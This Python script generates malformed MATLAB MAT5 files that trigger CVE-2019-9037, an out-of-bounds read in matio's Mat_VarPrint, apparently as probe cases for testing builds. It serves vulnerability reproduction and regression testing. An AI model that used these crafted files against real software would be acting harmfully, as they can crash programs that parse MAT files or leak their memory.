#!/usr/bin/env python3
"""Generate MAT5 probe files for matio.cve-2019-9037 (Mat_VarPrint over-read).

The reported failure is a stack-buffer-overflow READ in Mat_VarPrint
(src/mat.c): a local array `data_type_desc[23]` (indices 0..22) is indexed
by matvar->data_type, which can be MAT_T_ARRAY (23) or MAT_T_FUNCTION (24).

These cases vary the data-type tag byte of a compressed MAT_C_CHAR element
nested inside a 1x1 compressed cell array.  matdump's default mode reads
only variable info, but Mat_VarReadNextInfo5 on a cell calls ReadNextCell,
which calls Read5 on each small child element.  For a compressed CHAR child
Read5 sets
  matvar->data_type = TYPE_FROM_TAG(tag[0])
                    = ((tag[0] & 0xff) <= MAT_T_FUNCTION) ? (tag[0] & 0xff) : 0
(mat5.c, Read5 CHAR branch), so the value reaching Mat_VarPrint is clamped
to [0, 24].  matdump prints the cell's CHAR child through
print_default -> Mat_VarPrint, so the file reaches the indexed read.

Each generated file is named dtNN.mat where NN is the raw data-type tag byte.
Usage: vprint_make_cases.py OUTDIR
"""
import os
import struct
import sys
import zlib

# raw data-type tag bytes to probe; the comment is the clamped value and why
CASES = [
    1,    # -> 1  (INT8)      valid index, OK on every build
    18,   # -> 18 (UTF32)     valid index, OK on every build
    22,   # -> 22 (STRUCT)    last in-bounds index of the base [23] array
    23,   # -> 23 (ARRAY)     the PoC value: over-reads the base [23] array
    24,   # -> 24 (FUNCTION)  over-reads the base [23] array
    25,   # -> 0  (clamped)   TYPE_FROM_TAG maps >24 to MAT_T_UNKNOWN(0)
    100,  # -> 0  (clamped)
    255,  # -> 0  (clamped)
]

MAT_T_MATRIX = 14
MAT_T_COMPRESSED = 15
MAT_T_UINT32 = 6
MAT_T_INT32 = 5
MAT_T_INT8 = 1
MAT_C_CHAR = 4
MAT_C_CELL = 1


def subelement(dtype, payload):
    """A MAT5 subelement: 8-byte tag (type, nbytes) then payload padded to 8."""
    pad = (8 - (len(payload) % 8)) % 8
    return struct.pack("<II", dtype, len(payload)) + payload + b"\x00" * pad


def char_element(data_type_byte, name=b"x"):
    """A MAT_T_MATRIX element of class MAT_C_CHAR; its data tag type is the probe."""
    flags = subelement(MAT_T_UINT32, struct.pack("<II", MAT_C_CHAR, 0))
    dims = subelement(MAT_T_INT32, struct.pack("<ii", 1, 3))
    nm = subelement(MAT_T_INT8, name)
    data = subelement(data_type_byte, b"abc")
    body = flags + dims + nm + data
    return struct.pack("<II", MAT_T_MATRIX, len(body)) + body


def matrix_element(data_type_byte, name=b"c"):
    """A 1x1 cell array holding one CHAR child whose data tag type is the probe."""
    flags = subelement(MAT_T_UINT32, struct.pack("<II", MAT_C_CELL, 0))
    dims = subelement(MAT_T_INT32, struct.pack("<ii", 1, 1))
    nm = subelement(MAT_T_INT8, name)
    child = char_element(data_type_byte)
    body = flags + dims + nm + child
    return struct.pack("<II", MAT_T_MATRIX, len(body)) + body


def header():
    text = b"MATLAB 5.0 MAT-file, generated for matio.cve-2019-9037 probe"
    text = text + b" " * (116 - len(text))
    subsys = b" " * 8
    ver = struct.pack("<H", 0x0100)
    endian = b"IM"
    return text + subsys + ver + endian


def make_file(path, data_type_byte):
    elem = matrix_element(data_type_byte)
    comp = zlib.compress(elem)
    out = header() + struct.pack("<II", MAT_T_COMPRESSED, len(comp)) + comp
    with open(path, "wb") as f:
        f.write(out)


def main():
    outdir = sys.argv[1]
    os.makedirs(outdir, exist_ok=True)
    for b in CASES:
        make_file(os.path.join(outdir, "dt%d.mat" % b), b)
    print("wrote %d cases to %s" % (len(CASES), outdir))


if __name__ == "__main__":
    main()
